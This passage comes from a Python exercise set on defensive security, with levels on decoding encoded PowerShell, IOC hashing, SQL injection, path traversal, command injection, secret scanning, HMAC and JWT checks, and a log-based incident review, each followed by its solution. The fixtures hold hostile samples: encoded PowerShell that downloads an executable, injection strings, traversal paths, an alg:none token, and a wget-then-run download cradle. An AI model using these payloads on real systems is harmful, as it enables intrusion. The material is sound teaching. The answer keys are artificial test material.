4302 powershell.exe -ExecutionPolicy Bypass -EncodedCommand QQBkAGQALQBNAHAAUAByAGUAZgBlAHIAZQBuAGMAZQAgAC0ARQB4AGMAbAB1AHMAaQBvAG4AUABhAHQAaAAgAEMAOgBcAFUAcwBlAHIAcwBcAFAAdQBiAGwAaQBjAA==
4410 powershell.exe -File C:\Scripts\backup.ps1
```

```file cmdlines.txt case=shouty
5001 POWERSHELL.EXE -NoP -ENC dwBoAG8AYQBtAGkAIAAvAGEAbABsAA==
5002 pwsh -NonInteractive -encodedcommand SQBuAHYAbwBrAGUALQBXAGUAYgBSAGUAcQB1AGUAcwB0ACAAaAB0AHQAcAA6AC8ALwAxADkAOAAuADUAMQAuADEAMAAwAC4AMgAwAC8AcwB2AGMALgBlAHgAZQAgAC0ATwB1AHQARgBpAGwAZQAgACQAZQBuAHYAOgBUAEUATQBQAFwAcwB2AGMALgBlAHgAZQA=
5003 notepad.exe C:\enc\notes.txt
```

## starter

```python starter
import base64

with open("cmdlines.txt") as f:
    for line in f:
        pid, command = line.strip().split(" ", 1)
        words = command.split()
        # Find -enc / -EncodedCommand, decode the next word, print it.
```

## solution

```python solution
import base64

FLAGS = {"-enc", "-encodedcommand"}

with open("cmdlines.txt") as f:
    for line in f:
        pid, command = line.strip().split(" ", 1)
        words = command.split()
        for i, word in enumerate(words[:-1]):
            if word.lower() in FLAGS:
                decoded = base64.b64decode(words[i + 1]).decode("utf-16-le")
                print(f"PID {pid}: {decoded}")
                break
```

## hints

- Compare flags in lower case: `word.lower() in {"-enc", "-encodedcommand"}`.
- `enumerate(words)` gives each word with its position, so the value is `words[i + 1]`.
- `base64.b64decode(text)` returns bytes; `.decode("utf-16-le")` turns PowerShell's encoding back into text.
- A path such as `C:\enc\notes.txt` contains "enc" but is not the flag: match whole words.

## debrief

PowerShell accepts any unambiguous prefix of a parameter, so `-e`, `-en`, `-enc` and `-EncodedCommand` all work. Real detections match all of them, and also look at what the decoded script does: here, a download cradle and a Defender exclusion, both classic first steps of an intrusion.

## check

- case main: The sample process list
- case shouty: Odd capitalisation and a decoy path

@@@ level py-14
title: Single-byte XOR
act: 3
concepts: bytes.fromhex(), XOR, brute force
read: python-encoding

## brief

A malware sample hides its configuration behind **single-byte XOR**: every byte of the secret was XORed with the same key byte. XOR undoes itself, so XORing again with the right key gives the original text back.

`blob.hex` holds the hidden bytes as hex. Try every key from 1 to 255 and print the one whose result starts with `flag{`:

```text
key=0x5a flag{xor_is_not_encryption}
```

Print the key as two lower-case hex digits.

## files

```file blob.hex
3c363b3d212235280533290534352e053f343928232a2e33353427
```

```file blob.hex case=second
a5afa2a4b8acada69ca1bab7a69ca8a6bab09ca5a2afaf9ca5a2b0b7be
```

## starter

```python starter
with open("blob.hex") as f:
    data = bytes.fromhex(f.read().strip())

for key in range(1, 256):
    # XOR every byte of data with key and check the result.
    pass
```

## solution

```python solution
with open("blob.hex") as f:
    data = bytes.fromhex(f.read().strip())

for key in range(1, 256):
    plain = bytes(b ^ key for b in data)
    if plain.startswith(b"flag{"):
        print(f"key=0x{key:02x} {plain.decode()}")
        break
```

## hints

- `b ^ key` XORs one byte (a number from 0 to 255) with the key.
- `bytes(b ^ key for b in data)` builds the whole result.
- Compare bytes with bytes: `plain.startswith(b"flag{")`.
- `f"{key:02x}"` prints a number as two hex digits.

## debrief

Single-byte XOR is obfuscation, not encryption: 255 guesses always break it, and known text like `flag{`, `http` or `MZ` gives the key away immediately. Real secrets need a real cipher from a vetted library such as `cryptography`.

## check

- case main: The first sample
- case second: Another sample, another key

@@@ level py-15
title: IOC sweep
act: 3
concepts: hashlib, os.listdir(), reading bytes
read: python-hashing, python-files

## brief

Threat intelligence sent a list of SHA-256 hashes for known malware (`iocs.txt`, one `hash name` pair per line). Hash every file in the `samples` folder and report the matches, in filename order:

```text
MATCH invoice.exe Dropper.Kestrel
1 of 3 files matched
```

Open files in binary mode (`"rb"`) so the hash covers the exact bytes.

## files

```file iocs.txt
5e9d58655391d8d396ccdb28dda6c21474bcfe8366b5cc5ea32b370f112207e4 Dropper.Kestrel
bcc16bda3acf6411c0a8e48f219ac4b28f7c6b82ae9f4963c741d50549a91014 Loader.Packed
```

```file samples/invoice.exe
MZ-fake-dropper stage=1 c2=203.0.113.50
```

```file samples/cleanup.sh
#!/bin/sh
echo benign maintenance task
```

```file samples/report.pdf
quarterly-report.pdf placeholder
```

```file samples/update.exe case=wider
MZ-fake-loader packer=upx
```

```file samples/invoice2.exe case=wider
MZ-fake-dropper stage=1 c2=198.51.100.20
```

```file samples/a-copy.exe case=wider
MZ-fake-dropper stage=1 c2=203.0.113.50
```

## starter

```python starter
import hashlib
import os

iocs = {}
with open("iocs.txt") as f:
    for line in f:
        digest, name = line.split()
        iocs[digest] = name

for filename in sorted(os.listdir("samples")):
    path = os.path.join("samples", filename)
    # Hash the file and look the digest up in iocs.
```

## solution

```python solution
import hashlib
import os

iocs = {}
with open("iocs.txt") as f:
    for line in f:
        digest, name = line.split()
        iocs[digest] = name

files = sorted(os.listdir("samples"))
matched = 0
for filename in files:
    path = os.path.join("samples", filename)
    with open(path, "rb") as sample:
        digest = hashlib.sha256(sample.read()).hexdigest()
    if digest in iocs:
        print(f"MATCH {filename} {iocs[digest]}")
        matched += 1

print(f"{matched} of {len(files)} files matched")
```

## hints

- `hashlib.sha256(data).hexdigest()` gives the hash as lower-case hex.
- `open(path, "rb").read()` returns bytes, which is what `sha256` wants.
- Look the digest up in the dictionary with `digest in iocs`.

## debrief

Hash matching is exact: change one byte (as the second dropper in the hidden case does) and the hash no longer matches. That is why IOC hashes catch copies of known files but miss anything recompiled, and why detection also needs behaviour-based rules.

## check

- case main: The sample folder
- case wider: More samples, including a near-copy

@@@ level py-16
title: Password policy
act: 3
concepts: str methods, any(), lists of reasons
read: python-strings, python-functions

## brief

Write `check_password(password, banned)`. It returns a **list** of the rules the password breaks, in this order (an empty list means the password is acceptable):

1. `"too short"`: fewer than 12 characters
2. `"no uppercase"`, `"no lowercase"`, `"no digit"`
3. `"no symbol"`: no character that is not a letter or digit
4. `"banned"`: the password, in lower case, appears in `banned`

The checker calls your function with several passwords and a small banned list.

## starter

```python starter
def check_password(password, banned):
    problems = []
    # Add each broken rule to problems, in the order given.
    return problems
```

## solution

```python solution
def check_password(password, banned):
    problems = []
    if len(password) < 12:
        problems.append("too short")
    if not any(c.isupper() for c in password):
        problems.append("no uppercase")
    if not any(c.islower() for c in password):
        problems.append("no lowercase")
    if not any(c.isdigit() for c in password):
        problems.append("no digit")
    if all(c.isalnum() for c in password):
        problems.append("no symbol")
    if password.lower() in banned:
        problems.append("banned")
    return problems
```

```python tail
banned = {"password123!", "winter2025!", "letmein"}
for pw in ["Tr0ub4dor&3xyz", "short1!", "alllowercase123!", "ALLUPPER123!", "NoDigitsHere!!", "NoSymbols12345", "Password123!", "Winter2025!", "", "correct horse battery staple"]:
    print(repr(pw), check_password(pw, banned))
```

## hints

- `any(c.isupper() for c in password)` is `True` if at least one character is upper case.
- A symbol is any character where `c.isalnum()` is `False`; spaces count.
- Compare `password.lower()` with the banned list, so `Winter2025!` matches `winter2025!`.

## debrief

Current guidance (NIST SP 800-63B) actually favours length and a banned-password list over composition rules: `correct horse battery staple` fails two of these checks but is far stronger than `Winter2025!`, which passes most of them. Breached-password lists catch what composition rules miss.

## check

- case main: Checks every password

@@@ level py-17
title: Query injection
act: 4
concepts: sqlite3, parameterised queries, SQL injection
read: python-sqlite, vuln-sql-injection

## brief

A colleague's lookup function builds SQL by pasting the name into the query with an f-string. Run it and look at the output: the name `' OR '1'='1` returns **every user**, and the `UNION` input reads the whole table.

Fix `find_user` so the name is passed as a **parameter** (a `?` placeholder plus a tuple of values), never pasted into the SQL text. Normal lookups must keep working; the attack strings must return an empty list.

## starter

```python starter
import sqlite3

def find_user(conn, name):
    query = f"SELECT name, role FROM users WHERE name = '{name}'"
    return conn.execute(query).fetchall()
```

## solution

```python solution
import sqlite3

def find_user(conn, name):
    query = "SELECT name, role FROM users WHERE name = ?"
    return conn.execute(query, (name,)).fetchall()
```

```python tail
conn = sqlite3.connect(":memory:")
conn.execute("CREATE TABLE users (name TEXT, role TEXT)")
conn.executemany("INSERT INTO users VALUES (?, ?)", [("alice", "admin"), ("bob", "analyst"), ("carol", "analyst")])
for name in ["alice", "bob", "nobody", "' OR '1'='1", "alice'--", "x' UNION SELECT name, role FROM users--"]:
    print(repr(name), "->", find_user(conn, name))
```

## hints

- Put a `?` where the value goes: `"... WHERE name = ?"`.
- Pass the values as the second argument to `execute`: `conn.execute(query, (name,))`. The comma makes it a one-item tuple.
- With a placeholder, the database treats the input as data only, so quotes in the name cannot end the string.

## debrief

SQL injection (CWE-89) has been on the OWASP Top 10 since the list began. Escaping quotes by hand is not the fix: placeholders are, because the query and the data travel separately. Every database library has them (`?` in sqlite3, `%s` in psycopg, bound parameters in SQLAlchemy), and ORMs use them for you.

## check

- case main: Normal lookups and attack strings
- require /\?/: Use a ? placeholder in the query.
- forbid /\{name\}|%\s*name|\.format\(|\+\s*name|name\s*\+/: Do not build the query text from the name.

@@@ level py-18
title: Path traversal
act: 4
concepts: posixpath, normalising paths, allow-listing
read: python-paths, vuln-path-traversal

## brief

A download endpoint serves reports from `/srv/reports`. It joins the requested name onto that folder, which means `../../etc/passwd` walks straight out of it.

Write `safe_path(requested)`. It returns the full, normalised path when the result stays **inside** `BASE`, and otherwise raises `ValueError("outside the reports folder")`.

Watch for the sneaky one: `/srv/reports-old` starts with the text `/srv/reports` but is a different folder.

## starter

```python starter
import posixpath

BASE = "/srv/reports"

def safe_path(requested):
    # Return the full path, or raise ValueError("outside the reports folder").
    return posixpath.join(BASE, requested)
```

## solution

```python solution
import posixpath

BASE = "/srv/reports"

def safe_path(requested):
    full = posixpath.normpath(posixpath.join(BASE, requested))
    if full != BASE and not full.startswith(BASE + "/"):
        raise ValueError("outside the reports folder")
    return full
```

```python tail
for req in ["q1/summary.txt", "q1/../q2/summary.txt", "../../etc/passwd", "q1/../../secrets.txt", "/etc/shadow", "../reports-old/payroll.csv", "./q3//draft.txt", ".."]:
    try:
        print(req, "->", safe_path(req))
    except ValueError as error:
        print(req, "-> blocked:", error)
```

## hints

- `posixpath.join(BASE, requested)` then `posixpath.normpath(...)` resolves the `..` parts. Note that joining an absolute path such as `/etc/shadow` throws `BASE` away.
- After normalising, the path is safe only if it equals `BASE` or starts with `BASE + "/"`.
- The trailing slash in the check is what stops `/srv/reports-old`.

## debrief

Path traversal (CWE-22) still turns up in VPNs, file servers and web apps every year. Two habits prevent it: normalise first, then check against the allowed folder with a separator-aware test (`os.path.commonpath` or the trailing-slash check). Better still, map IDs to files on the server so users never send a path at all.

## check

- case main: Normal requests and escapes

@@@ level py-19
title: Shell game
act: 4
concepts: ipaddress, regular expressions, argument lists
read: python-subprocess, vuln-command-injection

## brief

A network tool builds a shell command with `"ping -c 1 " + host`. A host of `8.8.8.8; cat /etc/passwd` runs a second command, and a "host" of `-oProxyCommand=...` is read as an option instead of a name.

Rewrite `ping_command(host)` so it returns an **argument list** for `subprocess.run` (no shell): `["ping", "-c", "1", host]`. Before that, validate the host. Accept it only if it is:

- a valid IP address (use `ipaddress.ip_address`), or
- a hostname: dot-separated labels of letters, digits and hyphens, where no label starts or ends with a hyphen

Otherwise raise `ValueError(f"refusing {host!r}")`.

## starter

```python starter
import ipaddress
import re

def ping_command(host):
    return "ping -c 1 " + host
```

## solution

```python solution
import ipaddress
import re

LABEL = r"[A-Za-z0-9](?:[A-Za-z0-9-]{0,61}[A-Za-z0-9])?"
HOSTNAME = re.compile(rf"^{LABEL}(?:\.{LABEL})*$")

def is_ip(host):
    try:
        ipaddress.ip_address(host)
        return True
    except ValueError:
        return False

def ping_command(host):
    if not (is_ip(host) or HOSTNAME.fullmatch(host)):
        raise ValueError(f"refusing {host!r}")
    return ["ping", "-c", "1", host]
```

```python tail
for host in ["8.8.8.8", "intranet.local", "2001:db8::1", "web-01.corp.example", "8.8.8.8; cat /etc/passwd", "$(reboot)", "-oProxyCommand=evil", "bad-.example", "a b", ""]:
    try:
        print(repr(host), "->", ping_command(host))
    except ValueError as error:
        print(repr(host), "-> error:", error)
```

## hints

- `ipaddress.ip_address(host)` raises `ValueError` for anything that is not an address; wrap it in `try`/`except`.
- One label is `[A-Za-z0-9](?:[A-Za-z0-9-]{0,61}[A-Za-z0-9])?`; a hostname is one label followed by any number of `.label`.
- Use `fullmatch` (or anchor with `^...$`) so the whole string has to match.
- Return a list, not a string: with `subprocess.run(list)` there is no shell to inject into.

## debrief

Command injection (CWE-78) needs a shell; argument injection (CWE-88) needs only an option-shaped value. Passing a list to `subprocess.run` (and never `shell=True` with user input) removes the first; validating the value (or putting `--` before it, for tools that support it) removes the second.

## check

- case main: Good hosts and injection attempts
- forbid /return\s+["']ping|\+\s*host/: Return a list of arguments, not a command string.

@@@ level py-20
title: Dependency audit
act: 4
concepts: parsing requirements, version tuples, advisories
read: python-parsing, vuln-dependencies

## brief

Your own code can be perfect and still ship a vulnerable library. `requirements.txt` pins the project's packages; `advisories.json` lists known vulnerabilities, each with the version that **fixed** it. A pinned version is vulnerable when it is lower than the fixed version.

For each line of `requirements.txt`, in order:

- `name==version` below the fixed version: `VULNERABLE PyYAML 5.3.1: CVE-2020-14343 (fixed in 5.4)`
- anything not pinned with `==` (such as `flask>=2.0`): `UNPINNED flask`
- skip blank lines and `#` comments

Then print a total: `3 vulnerable, 1 unpinned`. Package names match case-insensitively. Compare versions as numbers: as text, `"2.4.0"` looks newer than `"2.31.0"`.

## files

```file requirements.txt
# web front end
PyYAML==5.3.1
requests==2.31.0
Jinja2==3.1.2

flask>=2.0
urllib3==2.0.4
cryptography==41.0.7
```

```file advisories.json
[
  {"package": "pyyaml", "id": "CVE-2020-14343", "fixed": "5.4", "summary": "Arbitrary code execution through full_load and FullLoader"},
  {"package": "requests", "id": "CVE-2023-32681", "fixed": "2.31.0", "summary": "Proxy-Authorization header leaked on HTTPS redirects"},
  {"package": "jinja2", "id": "CVE-2024-22195", "fixed": "3.1.3", "summary": "Cross-site scripting through the xmlattr filter"},
  {"package": "urllib3", "id": "CVE-2023-43804", "fixed": "2.0.6", "summary": "Cookie header kept on cross-origin redirects"},
  {"package": "pillow", "id": "CVE-2023-50447", "fixed": "10.2.0", "summary": "Code execution through PIL.ImageMath.eval"},
  {"package": "cryptography", "id": "CVE-2023-0286", "fixed": "39.0.1", "summary": "Type confusion in X.400 address processing in bundled OpenSSL"}
]
```

```file requirements.txt case=old
requests==2.4.0
Pillow==9.5.0
pillow-heif==0.10.0
cryptography==39.0.1
pyyaml==5.4
```

## starter

```python starter
import json

with open("advisories.json") as f:
    advisories = {a["package"]: a for a in json.load(f)}

def version_tuple(text):
    # "2.31.0" -> (2, 31, 0)
    pass

with open("requirements.txt") as f:
    for line in f:
        line = line.strip()
        # Skip blanks and comments, then check the package.
```

## solution

```python solution
import json

with open("advisories.json") as f:
    advisories = {a["package"]: a for a in json.load(f)}

def version_tuple(text):
    return tuple(int(part) for part in text.split("."))

vulnerable = 0
unpinned = 0
with open("requirements.txt") as f:
    for line in f:
        line = line.strip()
        if not line or line.startswith("#"):
            continue
        if "==" not in line:
            name = line.split(">")[0].split("<")[0].split("~")[0].split("=")[0].strip()
            print(f"UNPINNED {name}")
            unpinned += 1
            continue
        name, version = line.split("==")
        advisory = advisories.get(name.lower())
        if advisory and version_tuple(version) < version_tuple(advisory["fixed"]):
            print(f"VULNERABLE {name} {version}: {advisory['id']} (fixed in {advisory['fixed']})")
            vulnerable += 1

print(f"{vulnerable} vulnerable, {unpinned} unpinned")
```

## hints

- `tuple(int(p) for p in "2.31.0".split("."))` gives `(2, 31, 0)`, and tuples compare item by item, so `(2, 4, 0) < (2, 31, 0)`.
- Look the package up with `name.lower()`; the advisory keys are lower case.
- `pillow-heif` is a different package from `pillow`: match the whole name, not a prefix.
- For an unpinned line, the name is the part before the first `>`, `<`, `~` or `=`.

## debrief

This is what `pip-audit`, `npm audit`, Dependabot and OSV-Scanner do at scale: match exact package names and versions against an advisory database such as OSV. Pinning matters because an unpinned dependency can change under you, including to a hijacked release.

## check

- case main: The project's requirements
- case old: An older project

@@@ level py-21
title: Secret scanner
act: 4
concepts: os.walk(), regular expressions, enumerate()
read: python-regex, vuln-secrets

## brief

Before a repository goes public, scan it for **hard-coded secrets**. Walk every file under `repo/` and check each line against three rules:

| Rule | Pattern idea |
| --- | --- |
| `AWS access key` | `AKIA` followed by 16 upper-case letters or digits |
| `private key` | a `-----BEGIN ... PRIVATE KEY-----` line |
| `hardcoded password` | `password`, `passwd`, `secret` or `api_key` (any case), then `=` or `:`, then a quoted value of at least 8 characters |

Print each finding as `path:line: rule`, sorted by path then line number, and finish with `N findings`. A line matching several rules is reported once per rule, in the table's order.

## files

```file repo/app/config.py
DEBUG = False
AWS_ACCESS_KEY_ID = "AKIAIOSFODNN7EXAMPLE"
DATABASE_PASSWORD = "Sup3rS3cretDBpass"
TIMEOUT = 30
```

```file repo/deploy/keys/deploy_key
-----BEGIN OPENSSH PRIVATE KEY-----
b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAAAMwAAAAtzc2gtZW
-----END OPENSSH PRIVATE KEY-----
```

```file repo/README.md
# Billing service
Set the password = "" in your local .env file; never commit it.
api_key: "<your key here>"
```

```file repo/deploy/run.sh
#!/bin/sh
export API_KEY='k7Hs92Lm0QpX'
curl -u admin:hunter2 https://billing.internal/health
```

```file repo/app/settings.yaml case=more
secret: 'short'
Secret: "a-much-longer-secret-value"
token: "this rule does not cover tokens"
```

```file repo/app/aws.txt case=more
keys: AKIA1234567890ABCDEF and AKIAabcdefghijklmnop
```

## starter

```python starter
import os
import re

RULES = [
    ("AWS access key", re.compile(r"")),
    ("private key", re.compile(r"")),
    ("hardcoded password", re.compile(r"")),
]

for root, dirs, files in os.walk("repo"):
    for name in files:
        path = os.path.join(root, name)
        # Read the file line by line and test each rule.
```

## solution

```python solution
import os
import re

RULES = [
    ("AWS access key", re.compile(r"\bAKIA[0-9A-Z]{16}\b")),
    ("private key", re.compile(r"-----BEGIN [A-Z ]*PRIVATE KEY-----")),
    ("hardcoded password", re.compile(r"(?i)(password|passwd|secret|api_key)\s*[:=]\s*[\"'][^\"']{8,}[\"']")),
]

findings = []
for root, dirs, files in os.walk("repo"):
    for name in files:
        path = os.path.join(root, name)
        with open(path) as f:
            for number, line in enumerate(f, start=1):
                for rule, pattern in RULES:
                    if pattern.search(line):
                        findings.append((path, number, rule))

for path, number, rule in sorted(findings):
    print(f"{path}:{number}: {rule}")
print(f"{len(findings)} findings")
```

## hints

- `os.walk("repo")` yields `(folder, subfolders, files)` for every folder; join each file name onto its folder.
- `enumerate(f, start=1)` numbers the lines from 1.
- `(?i)` at the start of a pattern makes it case-insensitive. `[\"'][^\"']{8,}[\"']` is a quoted value of 8 or more characters.
- Collect `(path, line, rule)` tuples and sort them at the end; tuples sort by path, then line number. Keep each line's rules in table order.

## debrief

Leaked keys are found by bots within minutes of a push to a public repository. Tools such as gitleaks and trufflehog run rules like these (plus entropy checks) in CI. Note what yours got wrong both ways: it flagged the harmless placeholder in the README (a false positive) and missed `admin:hunter2` in the curl command (a false negative). Scanners reduce risk; secret managers remove it.

## check

- case main: The sample repository
- case more: More files to scan

@@@ level py-22
title: Signed webhooks
act: 4
concepts: hmac, hashlib, constant-time comparison
read: python-hashing, vuln-timing

## brief

Payment and code-hosting services sign each webhook: the header `X-Signature: sha256=<hex>` is an **HMAC-SHA256** of the raw body, keyed with a secret you share with the sender. Anyone can POST to your endpoint, so an unsigned or wrongly signed request must be rejected.

Write `verify(payload, signature)`:

- `payload` is the raw body as bytes; `signature` is the header text
- return `False` unless the header starts with `sha256=`
- compute the expected HMAC with `SECRET` and compare it using `hmac.compare_digest`, never `==`

## starter

```python starter
import hashlib
import hmac

SECRET = b"whsec_breakpoint_demo"

def verify(payload, signature):
    # TODO: check the signature properly
    return True
```

## solution

```python solution
import hashlib
import hmac

SECRET = b"whsec_breakpoint_demo"

def verify(payload, signature):
    if not signature.startswith("sha256="):
        return False
    expected = hmac.new(SECRET, payload, hashlib.sha256).hexdigest()
    return hmac.compare_digest(expected, signature[len("sha256="):])
```

```python tail
body = b'{"event":"payment.succeeded","amount":4200}'
good = "sha256=" + hmac.new(SECRET, body, hashlib.sha256).hexdigest()
print("valid:", verify(body, good))
print("tampered body:", verify(b'{"event":"payment.succeeded","amount":9999}', good))
print("wrong secret:", verify(body, "sha256=" + hmac.new(b"guess", body, hashlib.sha256).hexdigest()))
print("no prefix:", verify(body, good[len("sha256="):]))
print("sha1 prefix:", verify(body, "sha1=" + good[len("sha256="):]))
print("empty:", verify(body, ""))
```

## hints

- `hmac.new(SECRET, payload, hashlib.sha256).hexdigest()` is the expected signature, without the prefix.
- Strip `sha256=` from the header before comparing.
- `hmac.compare_digest(a, b)` takes the same time whether the first or last character differs, so an attacker cannot learn the signature one character at a time.

## debrief

Comparing secrets with `==` stops at the first different character, which leaks timing information (CWE-208). `hmac.compare_digest` and `secrets.compare_digest` exist for exactly this. The other common webhook mistake is verifying a re-serialised JSON body instead of the raw bytes that were signed.

## check

- case main: Valid and invalid signatures
- require /compare_digest/: Compare the signatures with hmac.compare_digest.

@@@ level py-23
title: Token triage
act: 4
concepts: JWT structure, base64url, HMAC verification
read: python-encoding, vuln-jwt

## brief

A JSON Web Token is `header.payload.signature`, each part base64url-encoded without `=` padding. The header says which algorithm signed it; the payload holds claims such as `sub`, `role` and `exp` (expiry, in Unix seconds).

Check every token in `tokens.txt` and print one verdict per token, numbered from 1:

1. if the header's `alg` is not exactly `HS256`: `REJECT alg=<alg>`
2. if the signature is wrong: `REJECT bad signature`
3. if `exp` is earlier than `NOW`: `REJECT expired`
4. otherwise: `ACCEPT sub=<sub> role=<role>`

The signature is HMAC-SHA256 over the text `header.payload` with `SECRET`, base64url-encoded without padding.

## files

```file tokens.txt
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJhbmEiLCJyb2xlIjoiYW5hbHlzdCIsImV4cCI6MTc0MTk0ODIwMH0.vG1dpw7a5pxr-sN3GMAQfl35iM-LJek_vAEyP1yWIqM
eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJhbmEiLCJyb2xlIjoiYWRtaW4iLCJleHAiOjE3NDE5NDgyMDB9.
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJhbmEiLCJyb2xlIjoiYWRtaW4iLCJleHAiOjE3NDE5NDgyMDB9.lGcrj7VFeFw9mWll3IWvvYEe9l1Y4y8U-ie4lwVImwQ
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJyYWoiLCJyb2xlIjoiYW5hbHlzdCIsImV4cCI6MTc0MTkwMDAwMH0.G90tgAEIWWHxEYjJ_ekL2OgSvAOsfJAI-d0fyXPup8A
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJsZWUiLCJyb2xlIjoiYWRtaW4iLCJleHAiOjE3NDE5OTAwMDB9.pwFWnhgJoWzAhQRpH4j-M4WR_ctQgvDftCa4fTGnSkA
```

```file tokens.txt case=tricky
eyJhbGciOiJIUzUxMiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJraW0iLCJyb2xlIjoiYWRtaW4iLCJleHAiOjE3NDE5OTAwMDB9.40lVVKN-GN6tTmdBms1KC_RQEGryJQ3qyFavxl6qEdY
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJraW0iLCJyb2xlIjoiYW5hbHlzdCIsImV4cCI6MTc0MTk0NDYwMX0.fNgZ5x3jTgN7z2KICUbyjojez_rzBtCkEtP7CTWZZec
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJraW0iLCJyb2xlIjoiYW5hbHlzdCIsImV4cCI6MTc0MTk0NDU5OX0.B2PWyoaUp5YSXIwO8rsDC3KCzIZ4_0eI5oLAyGLPpHA
eyJhbGciOiJOb25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJraW0iLCJyb2xlIjoiYWRtaW4iLCJleHAiOjE3NDE5OTAwMDB9.x
```

## starter

```python starter
import base64
import hashlib
import hmac
import json

SECRET = b"breakpoint-hs256-demo-secret"
NOW = 1741944600  # 14 March 2025, 09:30 UTC

def b64url_decode(part):
    # base64url without padding: add "=" until the length is a multiple of 4
    return base64.urlsafe_b64decode(part + "=" * (-len(part) % 4))

def b64url_encode(raw):
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode()

with open("tokens.txt") as f:
    tokens = [line.strip() for line in f if line.strip()]

for number, token in enumerate(tokens, start=1):
    header_part, payload_part, signature = token.split(".")
    # Decode the header and payload, then apply the rules in order.
```

## solution

```python solution
import base64
import hashlib
import hmac
import json

SECRET = b"breakpoint-hs256-demo-secret"
NOW = 1741944600  # 14 March 2025, 09:30 UTC

def b64url_decode(part):
    return base64.urlsafe_b64decode(part + "=" * (-len(part) % 4))

def b64url_encode(raw):
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode()

def verdict(token):
    header_part, payload_part, signature = token.split(".")
    header = json.loads(b64url_decode(header_part))
    payload = json.loads(b64url_decode(payload_part))
    if header.get("alg") != "HS256":
        return f"REJECT alg={header.get('alg')}"
    signed = f"{header_part}.{payload_part}".encode()
    expected = b64url_encode(hmac.new(SECRET, signed, hashlib.sha256).digest())
    if not hmac.compare_digest(expected, signature):
        return "REJECT bad signature"
    if payload["exp"] < NOW:
        return "REJECT expired"
    return f"ACCEPT sub={payload['sub']} role={payload['role']}"

with open("tokens.txt") as f:
    tokens = [line.strip() for line in f if line.strip()]

for number, token in enumerate(tokens, start=1):
    print(f"token {number}: {verdict(token)}")
```

## hints

- `json.loads(b64url_decode(part))` turns a header or payload into a dictionary.
- Check `alg` first and compare it exactly: `"None"` and `"HS512"` are rejected too, because the server only signs with HS256.
- The signature covers the original text `header_part + "." + payload_part`, not the decoded JSON.
- Print `token N: ...` for each token, numbering from 1.

## debrief

The `alg: none` trick (and its cousin, swapping RS256 for HS256) broke many JWT libraries around 2015: they trusted the token's own header to say how to verify it. The fix is to pin the algorithm on the server, which is what PyJWT's required `algorithms=["HS256"]` argument does. Also note the expiry boundary: `exp` one second after `NOW` is still valid.

## check

- case main: The sample tokens
- case tricky: Other algorithms and expiry edges

@@@ level py-24
title: The long night
act: 4
difficulty: boss
concepts: everything so far
read: python-regex, python-datetime, python-collections

## brief

Something happened overnight on `web01`. You have three logs:

- `auth.log`: SSH logins
- `access.log`: the web server's requests (`ip - - [time] "METHOD path HTTP/1.1" status size`)
- `audit.log`: commands run on the host (`HH:MM:SS user=<name> exe=<command>`)

Build the incident summary:

1. The **attacker** is the IP with the most failed passwords. Count its failures.
2. The **compromised account** is the first account that then logged in successfully (`Accepted password`) **from that IP**; note the time.
3. **Web activity**: count that IP's requests. A request is suspicious when its path contains `/admin`, `cmd=` or `../`. List the suspicious paths in log order.
4. **Commands**: list the audit entries for the compromised account at or after the login time.

```text
Attacker: 203.0.113.77
Failed attempts: 6
Compromised account: deploy at 02:41:17
Web requests: 4 (2 suspicious)
  /admin/backup.zip
  /upload.php?cmd=id
Commands by deploy:
  02:42:03 /usr/bin/wget http://203.0.113.77/x.sh
  02:42:09 /bin/sh x.sh
```

If the attacker never logged in, print `Compromised account: none` and skip the command list. If there are no suspicious paths, print just the count line.

## files

```file auth.log
Mar 14 02:30:01 web01 sshd[3001]: Failed password for root from 203.0.113.77 port 40001 ssh2
Mar 14 02:30:09 web01 sshd[3002]: Failed password for root from 203.0.113.77 port 40002 ssh2
Mar 14 02:31:40 web01 sshd[3005]: Failed password for ana from 10.0.4.20 port 50000 ssh2
Mar 14 02:31:45 web01 sshd[3006]: Accepted password for ana from 10.0.4.20 port 50001 ssh2
Mar 14 02:35:12 web01 sshd[3010]: Failed password for invalid user admin from 203.0.113.77 port 40011 ssh2
Mar 14 02:36:30 web01 sshd[3012]: Failed password for deploy from 203.0.113.77 port 40013 ssh2
Mar 14 02:38:02 web01 sshd[3013]: Failed password for deploy from 198.51.100.23 port 41000 ssh2
Mar 14 02:39:44 web01 sshd[3015]: Failed password for deploy from 203.0.113.77 port 40019 ssh2
Mar 14 02:40:58 web01 sshd[3018]: Failed password for deploy from 203.0.113.77 port 40021 ssh2
Mar 14 02:41:17 web01 sshd[3020]: Accepted password for deploy from 203.0.113.77 port 40022 ssh2
```

```file access.log
10.0.4.20 - - [14/Mar/2025:02:32:10 +0000] "GET /dashboard HTTP/1.1" 200 5120
203.0.113.77 - - [14/Mar/2025:02:28:00 +0000] "GET / HTTP/1.1" 200 1043
203.0.113.77 - - [14/Mar/2025:02:28:05 +0000] "GET /admin/backup.zip HTTP/1.1" 200 4482201
198.51.100.23 - - [14/Mar/2025:02:29:00 +0000] "GET /wp-login.php HTTP/1.1" 404 162
203.0.113.77 - - [14/Mar/2025:02:43:10 +0000] "POST /upload.php HTTP/1.1" 200 88
203.0.113.77 - - [14/Mar/2025:02:43:12 +0000] "GET /upload.php?cmd=id HTTP/1.1" 200 54
```

```file audit.log
02:31:50 user=ana exe=/usr/bin/ls /var/www
02:40:00 user=deploy exe=/usr/bin/git pull
02:42:03 user=deploy exe=/usr/bin/wget http://203.0.113.77/x.sh
02:42:09 user=deploy exe=/bin/sh x.sh
02:42:15 user=root exe=/usr/sbin/useradd -o -u 0 backup
02:44:40 user=ana exe=/usr/bin/vim notes.txt
```

```file auth.log case=failed-attack
